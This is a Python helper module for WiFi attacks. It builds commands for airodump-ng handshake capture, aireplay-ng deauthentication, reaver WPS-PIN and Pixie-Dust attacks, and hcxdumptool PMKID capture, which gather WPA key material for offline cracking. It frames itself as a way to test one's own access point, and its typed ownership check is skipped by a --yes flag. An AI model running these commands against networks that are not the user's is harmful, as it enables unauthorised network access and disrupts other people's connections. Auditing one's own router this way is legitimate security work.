"""Handshake / PMKID capture helper.

This orchestrates the standard aircrack-ng suite to capture a WPA handshake
from YOUR OWN access point. Capturing a handshake is how an attacker gets
the material for an offline crack; capturing your own lets you then test it
with crack.py.

This step needs real wireless hardware in monitor mode and root. It will
NOT run in a cloud container (no WiFi radio) -- it is meant to be run on your
own Linux machine with a compatible adapter.

The tool refuses to proceed unless you confirm you own / are authorised to
test the target network. Capturing handshakes from networks you do not own
is illegal in most jurisdictions.
"""

from __future__ import annotations

import shutil
import subprocess
import sys

REQUIRED_TOOLS = ["airmon-ng", "airodump-ng", "aireplay-ng"]


def check_tools(tools=None) -> list:
    """Return the list of required tools that are MISSING from PATH."""
    return [t for t in (tools or REQUIRED_TOOLS) if shutil.which(t) is None]


def build_scan_wps_command(interface: str) -> list:
    """`wash` lists nearby APs and flags which have WPS enabled."""
    return ["wash", "-i", interface]


def build_wps_attack_command(interface: str, bssid: str, channel: str,
                             pixie: bool = True) -> list:
    """Reaver WPS-PIN / Pixie-Dust attack against your own router.

    WPS is a separate weakness from the WiFi password: a vulnerable router
    hands over the WPA key via an 8-digit PIN that is often brute-forceable
    in hours (or seconds with Pixie Dust), no matter how strong your password.
    If this succeeds against your AP, disable WPS.
    """
    cmd = ["reaver", "-i", interface, "-b", bssid, "-c", str(channel), "-vv"]
    if pixie:
        cmd += ["-K", "1"]  # Pixie-Dust mode
    return cmd


def build_pmkid_capture_command(interface: str, out_file: str) -> list:
    """Clientless PMKID capture via hcxdumptool.

    The PMKID attack pulls crackable material straight from the router's first
    response -- no connected device and no deauth needed. It is often the
    fastest way to get something to crack offline.
    """
    return ["hcxdumptool", "-i", interface, "-o", out_file,
            "--enable_status=1"]


def confirm_ownership(bssid: str, essid: str, assume_yes: bool = False) -> bool:
    print()
    print("  AUTHORISATION CHECK")
    print("  -------------------")
    print(f"  Target BSSID : {bssid or '(not set)'}")
    print(f"  Target ESSID : {essid or '(not set)'}")
    print()
    print("  Capturing a WPA handshake from a network you do not own or")
    print("  are not explicitly authorised to test is illegal.")
    print()
    if assume_yes:
        print("  --yes supplied; proceeding on your assertion of ownership.")
        return True
    answer = input("  Type 'I OWN THIS NETWORK' to continue: ").strip()
    return answer == "I OWN THIS NETWORK"


def build_scan_command(interface: str) -> list:
    """Command to list nearby APs so you can find your own BSSID/channel."""
    return ["airodump-ng", interface]


def build_capture_command(
    interface: str, bssid: str, channel: str, out_prefix: str
) -> list:
    return [
        "airodump-ng",
        "--bssid", bssid,
        "--channel", str(channel),
        "--write", out_prefix,
        interface,
    ]


def build_deauth_command(interface: str, bssid: str, client: str = "") -> list:
    """A single deauth to encourage a device to reconnect (and handshake).

    Only ever aim this at your own devices on your own AP.
    """
    cmd = ["aireplay-ng", "--deauth", "1", "-a", bssid]
    if client:
        cmd += ["-c", client]
    cmd += [interface]
    return cmd


def run(cmd: list) -> int:
    print(f"  $ {' '.join(cmd)}")
    try:
        return subprocess.call(cmd)
    except FileNotFoundError:
        print(f"  ! {cmd[0]} not found on PATH.", file=sys.stderr)
        return 127
